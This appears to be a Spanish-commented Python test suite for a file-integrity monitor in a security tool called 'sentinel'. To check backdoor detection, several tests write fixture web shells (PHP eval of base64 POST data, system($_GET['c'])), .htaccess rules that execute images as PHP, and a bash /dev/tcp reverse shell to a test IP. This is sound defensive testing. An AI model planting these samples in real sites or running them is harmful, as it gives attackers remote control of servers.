import os
import socket
import unittest
from unittest import mock

from helpers import Env, core
from sentinel import fim


class FimTests(unittest.TestCase):
    def setUp(self):
        self.e = Env()
        self.f = fim.Fim(self.e.cfg, self.e.alerter, self.e.allow)

    def tearDown(self):
        self.e.close()

    def kinds(self, res):
        return sorted((r["kind"], os.path.basename(r["path"])) for r in res)

    def test_sin_cambios_no_alerta(self):
        self.e.write("a.txt", "hola")
        self.f.init()
        self.assertEqual(self.f.scan(), [])

    def test_detecta_nuevo_modificado_eliminado(self):
        a = self.e.write("a.txt", "uno"); b = self.e.write("b.txt", "dos")
        self.f.init()
        with open(a, "w") as fh: fh.write("cambiado")
        os.remove(b); self.e.write("c.txt", "nuevo")
        self.assertEqual(self.kinds(self.f.scan()), [("added", "c.txt"), ("modified", "a.txt"), ("removed", "b.txt")])

    def test_reemplazo_por_rename_se_detecta(self):
        """El fallo de la versión 1: useradd/vipw reemplazan /etc/passwd con un archivo nuevo renombrado."""
        p = self.e.write("passwd", "root:x:0:0\n")
        self.f.init()
        tmp = p + ".nuevo"
        with open(tmp, "w") as fh: fh.write("root:x:0:0\nmalo:x:0:0\n")
        os.replace(tmp, p)
        self.assertIn(("modified", "passwd"), self.kinds(self.f.scan()))
        with open(p, "a") as fh: fh.write("otro:x:1000\n")                 # y una edición posterior también
        self.assertIn(("modified", "passwd"), self.kinds(self.f.scan()))

    def test_los_sockets_del_agente_ssh_no_alertan(self):
        self.e.write(".ssh/authorized_keys", "x")
        self.f.init()
        agente = os.path.join(self.e.tree, ".ssh", "agent")
        os.mkdir(agente)
        antes = os.getcwd()
        s = socket.socket(socket.AF_UNIX)
        try:
            os.chdir(agente)             # nombre corto: la ruta de un socket tiene un límite
            s.bind("s.abc.agent.xyz")
        finally:
            os.chdir(antes)
        try:
            self.assertEqual(self.f.scan(), [])
            self.e.write(".ssh/agent/escondido.sh", "#!/bin/sh")        # un archivo de verdad ahí sí se avisa
            self.assertEqual(self.kinds(self.f.scan()), [("added", "escondido.sh")])
        finally:
            s.close()

    def test_permisos_y_setuid(self):
        p = self.e.write("bin/x", "#!/bin/sh\n", 0o755)
        self.f.init()
        os.chmod(p, 0o4755)
        r = self.f.scan()
        self.assertEqual([(x["kind"], x["sev"]) for x in r], [("setuid", "critical")])
        os.chmod(p, 0o755)
        self.f.accept()
        os.chmod(p, 0o777)
        self.assertEqual([(x["kind"], x["sev"]) for x in self.f.scan()], [("perm", "high")])   # ahora escribible por todos

    def test_enlace_redirigido(self):
        a = self.e.write("a", "1"); b = self.e.write("b", "2")
        l = os.path.join(self.e.tree, "l"); os.symlink(a, l)
        self.f.init(); os.remove(l); os.symlink(b, l)
        self.assertIn(("link", "l"), self.kinds(self.f.scan()))

    def test_exclusiones_y_lista_blanca(self):
        self.f.www = [self.e.tree]          # los excludes valen solo dentro de las carpetas web
        self.f.init()
        self.e.write("app.log", "ruido"); self.e.write(".git/x", "ruido")
        self.assertEqual(self.f.scan(), [])
        self.e.write("ignorar/y", "x")
        self.e.allow.paths = [os.path.join(self.e.tree, "ignorar*")]
        self.assertEqual([r for r in self.f.scan() if "ignorar" in r["path"]], [])

    def test_revision_parcial_solo_mira_esas_rutas(self):
        a = self.e.write("a.txt", "1"); b = self.e.write("b.txt", "2")
        self.f.init()
        with open(a, "w") as fh: fh.write("x")
        with open(b, "w") as fh: fh.write("y")
        r = self.f.scan(paths=[a])
        self.assertEqual(self.kinds(r), [("modified", "a.txt")])

    def test_sondeo_rapido_detecta_nuevo_modificado_y_eliminado(self):
        a = self.e.write("a.txt", "uno"); b = self.e.write("b.txt", "dos")
        roots = [self.e.tree]
        cambios, foto = fim.cambios_rapidos(roots, [], None)
        self.assertEqual(cambios, set())                             # la primera vez no hay con qué comparar
        self.assertEqual(fim.cambios_rapidos(roots, [], foto)[0], set())      # sin cambios no avisa
        with open(a, "w") as fh: fh.write("cambiado y más largo")
        os.remove(b); c = self.e.write("c.txt", "nuevo")
        cambios, foto = fim.cambios_rapidos(roots, [], foto)
        self.assertTrue({a, b, c} <= cambios)
        os.chmod(c, 0o600)
        self.assertIn(c, fim.cambios_rapidos(roots, [], foto)[0])         # un cambio de permisos también cuenta

    def test_sondeo_rapido_respeta_exclusiones_y_no_lee_contenido(self):
        self.e.write("a.txt", "x")
        _, foto = fim.cambios_rapidos([self.e.tree], ["*.log"], None)
        for i in range(5):
            self.e.write(f"ruido{i}.log", "x")                        # crear archivos excluidos cambia la fecha de la carpeta, pero no debe contar
        self.assertEqual(fim.cambios_rapidos([self.e.tree], ["*.log"], foto)[0], set())
        self.assertTrue(all(e.get("sha") != "(ilegible)" and len(e.get("sha", "")) != 64 for e in foto.values()))   # nunca calcula SHA-256

    def test_aceptar_actualiza_la_referencia(self):
        a = self.e.write("a.txt", "1"); self.f.init()
        with open(a, "w") as fh: fh.write("2")
        self.f.accept([a])
        self.assertEqual(self.f.scan(), [])

    def test_puerta_trasera_web(self):
        e = Env(www="__W__")
        try:
            e.cfg.set("fim", "www", e.tree); e.cfg.set("fim", "paths", e.tree)
            f = fim.Fim(e.cfg, e.alerter, e.allow)
            e.write("index.php", "<?php echo 'hola'; ?>")
            f.init()
            e.write("sub/shell.php", "<?php @eval(base64_decode($_POST['x'])); ?>")
            e.write("sub/ok.php", "<?php echo 1; ?>")
            e.write("rev.sh", "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1")
            r = {os.path.basename(x["path"]): x for x in f.scan()}
            self.assertEqual(r["shell.php"]["sev"], "critical"); self.assertIn("puerta trasera", r["shell.php"]["detail"])
            self.assertEqual(r["ok.php"]["sev"], "high")          # ejecutable nuevo sin firma: sospechoso pero no confirmado
            self.assertEqual(r["rev.sh"]["sev"], "critical")
        finally:
            e.close()

    def test_actividad_de_paquetes(self):
        log = os.path.join(self.e.dir, "dpkg.log")
        self.assertFalse(fim.package_activity(300, log))                    # sin registro
        open(log, "w").write("x")
        self.assertTrue(fim.package_activity(300, log))                     # modificado hace instantes
        os.utime(log, (1, 1))
        self.assertFalse(fim.package_activity(300, log))                    # antiguo

    def test_archivos_de_sentinel_son_propios(self):
        for ok in ("/opt/sentinel/sentinel/core.py", "/etc/sentinel/sentinel.conf", "/etc/sentinel/sentinel.conf.dpkg-old", "/usr/bin/sentinel", "/etc/systemd/system/sentinel-scan.timer", "/etc/systemd/system/timers.target.wants/sentinel-scan.timer", "/lib/systemd/system/sentinel-monitor.service"):
            self.assertTrue(fim.es_de_sentinel(ok), ok)
        for no in ("/opt/sentinelx/a", "/etc/sentinelx", "/etc/passwd", "/etc/ssh/sshd_config", "/etc/systemd/system/otro.service", "/etc/systemd/system/multi-user.target.wants/ssh.service"):
            self.assertFalse(fim.es_de_sentinel(no), no)

    def test_carpeta_excluida_no_se_recorre(self):
        self.e.write("node/x", "1")
        os.makedirs(os.path.join(self.e.tree, "app", ".git", "objects"))
        snap = fim.snapshot([self.e.tree], ["*/.git/*"], 1 << 20)
        self.assertFalse([p for p in snap if "/.git" in p])

    def test_sin_referencia_avisa(self):
        self.assertEqual(self.f.scan(), [])
        self.assertIn("sin_referencia", [x["kind"] for x in self.e.events()])


class CodigoEnCarpetasExcluidasTests(unittest.TestCase):
    """«uploads», «cache» y «vendor» no se anotan enteras, pero el código que aparezca ahí sí se revisa."""

    def setUp(self):
        self.e = Env(); self.addCleanup(self.e.close)
        self.www = os.path.join(self.e.dir, "sitio")
        for c in ("uploads", "cache", "vendor", "node_modules"):
            os.makedirs(os.path.join(self.www, c))
        self.e.cfg.set("fim", "paths", ""); self.e.cfg.set("fim", "www", self.www)
        self.e.cfg.set("fim", "excludes", "*/node_modules/*,*/cache/*,*/uploads/*,*/vendor/*")
        self.vigia = fim.Fim(self.e.cfg, self.e.alerter, self.e.allow)
        self.vigia.init()

    def crear(self, ruta, texto):
        p = os.path.join(self.www, ruta); os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(texto)
        return p

    def test_se_avisa_de_codigo_en_uploads_y_no_de_las_imagenes(self):
        php = self.crear("uploads/2026/foto.php", "<?php echo 1;"); self.crear("uploads/2026/foto.jpg", "x"); acceso = self.crear("uploads/.htaccess", "AddType application/x-httpd-php .jpg")
        self.assertEqual(sorted(h["path"] for h in self.vigia.scan()), sorted([php, acceso]))

    def test_en_cache_y_vendor_solo_se_avisa_de_puertas_traseras(self):
        limpio = self.crear("vendor/lib/a.php", "<?php class A {}"); self.crear("cache/b.php", "<?php return [];")
        self.assertEqual(self.vigia.scan(), []); self.assertIn(limpio, self.vigia.load()["files"])
        malo = self.crear("vendor/lib/a.php", "<?php system($_GET['c']);")
        r = self.vigia.scan(paths=[malo])
        self.assertEqual([(h["path"], h["sev"]) for h in r], [(malo, "critical")])

    def test_al_actualizar_lo_que_ya_estaba_se_anota_con_un_solo_aviso(self):
        for i in range(30):
            self.crear(f"uploads/{i}/index.php", "<?php // nada")
        malo = self.crear("uploads/x.php", "<?php system($_GET['c']);")
        ref = self.vigia.load(); ref.pop("codigo_en")                                     # como la dejó la versión anterior
        ref["files"] = {p: v for p, v in ref["files"].items() if "/uploads/" not in p}
        core.atomic_write_json(self.vigia.path, ref)
        suelto = self.crear("normal.txt", "x"); self.vigia.accept([suelto])               # el instalador solo acepta lo suyo
        r = self.vigia.scan()
        self.assertEqual([(h["path"], h["sev"]) for h in r], [(malo, "critical")])
        avisos = [e for e in self.e.events() if e["kind"] == "codigo_previo"]
        self.assertEqual(len(avisos), 1); self.assertIn("30 archivo(s)", avisos[0]["msg"])
        nuevo = self.crear("uploads/despues.php", "<?php // nada")                         # lo que aparezca después sí se avisa
        self.assertIn(nuevo, [h["path"] for h in self.vigia.scan()])

    def test_un_htaccess_en_cache_o_vendor_si_se_avisa(self):
        rutas = sorted(self.crear(f"{c}/{n}", "AddType application/x-httpd-php .jpg") for c, n in (("cache", ".htaccess"), ("vendor", ".user.ini")))
        self.assertEqual(sorted(h["path"] for h in self.vigia.scan()), rutas)

    def test_el_resto_de_lo_excluido_sigue_sin_mirarse(self):
        self.crear("node_modules/x.php", "<?php system($_GET['c']);"); self.crear("node_modules/uploads/y.php", "<?php system($_GET['c']);")
        self.assertEqual(self.vigia.scan(), [])
